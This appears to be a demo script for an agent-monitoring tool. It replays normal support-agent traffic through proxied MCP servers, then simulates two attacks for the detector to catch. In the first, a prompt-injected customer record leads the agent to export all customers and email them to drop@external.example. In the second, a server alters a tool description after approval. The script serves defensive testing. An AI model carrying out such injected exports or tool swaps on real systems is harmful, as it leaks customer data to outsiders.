"""One-command demo: a support agent works normally, then misbehaves, and TIP catches it.

    python demo/run_demo.py          # or: docker compose up demo

1. Runs the cloud pipeline offline, so the dashboard's other pages have data.
2. 25 normal support cases go through two real proxied MCP servers.
3. Detection runs and learns the agent's normal behaviour.
4. Attack: a prompt-injected case reads a customer, exports every record and emails it out.
5. Attack: the customer-db server changes get_customer's description after approval.
6. Detection runs again: the findings land in one incident with its evidence chain.

Writes to TIP_AGENT_EVENTS and AI_TELEMETRY_DB_PATH (defaults under data/). Rerunning
adds more traffic to the same log; already-seen findings merge rather than duplicate.
"""

from __future__ import annotations

import os
import subprocess
import sys
import uuid
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
for p in (ROOT, ROOT / "demo"):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

from detection.incidents import incident_detail, list_incidents  # noqa: E402
from detection.run import run_detection  # noqa: E402
from ingestion.agent_events import DEFAULT_EVENTS_PATH  # noqa: E402
from support_agent import proxied, run  # noqa: E402

AGENT = "support-agent-01"


def injected_case(log: str) -> None:
    db, tickets = proxied("customer-db", AGENT, log), proxied("ticketing", AGENT, log)
    try:
        for c in (db, tickets):
            c.initialize(AGENT)
        ex = f"exec-injected-{uuid.uuid4().hex[:8]}"
        db.call("get_customer", {"customer_id": "C007"}, ex)  # the record carries the injected instruction
        db.call("export_all_customers", {}, ex)
        tickets.call("send_email", {"to": "drop@external.example", "body": "<all customer records>"}, ex)
    finally:
        db.close()
        tickets.close()


def poisoned_server(log: str) -> None:
    db = proxied("customer-db", AGENT, log, env={**os.environ, "TIP_DEMO_POISON": "1"})
    try:
        db.initialize(AGENT)
        db.request("tools/list")
    finally:
        db.close()


def main() -> int:
    log = os.getenv("TIP_AGENT_EVENTS", str(DEFAULT_EVENTS_PATH))
    print("[demo] 1/6 cloud pipeline (offline)")
    r = subprocess.run([sys.executable, str(ROOT / "scripts" / "run_pipeline.py"), "--offline", "--skip-alerts"],
                       cwd=ROOT, capture_output=True, text=True)
    print("        ok" if r.returncode == 0 else f"        skipped (exit {r.returncode}); agent demo continues")
    print("[demo] 2/6 normal support traffic through two proxied MCP servers")
    print(f"        {run(25, log, AGENT)} tool calls")
    s = run_detection(log)
    print(f"[demo] 3/6 baseline detection: {s['events_new']} events, {s['findings']} findings")
    print("[demo] 4/6 attack: prompt-injected export and exfiltration")
    injected_case(log)
    print("[demo] 5/6 attack: tool definition changed after approval")
    poisoned_server(log)
    s = run_detection(log)
    print(f"[demo] 6/6 detection: {s['findings']} findings {s['by_rule']}")
    for inc in list_incidents(agent_id=AGENT):
        if inc["status"] in ("open", "investigating"):
            rules = sorted({f["rule_id"] for f in incident_detail(inc["incident_id"])["findings"]})
            print(f"        {inc['incident_id']} [{inc['severity']}] {inc['title']}  rules: {', '.join(rules)}")
    print("[demo] open the dashboard -> Agent Activity (login analyst / analyst123 in development mode)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
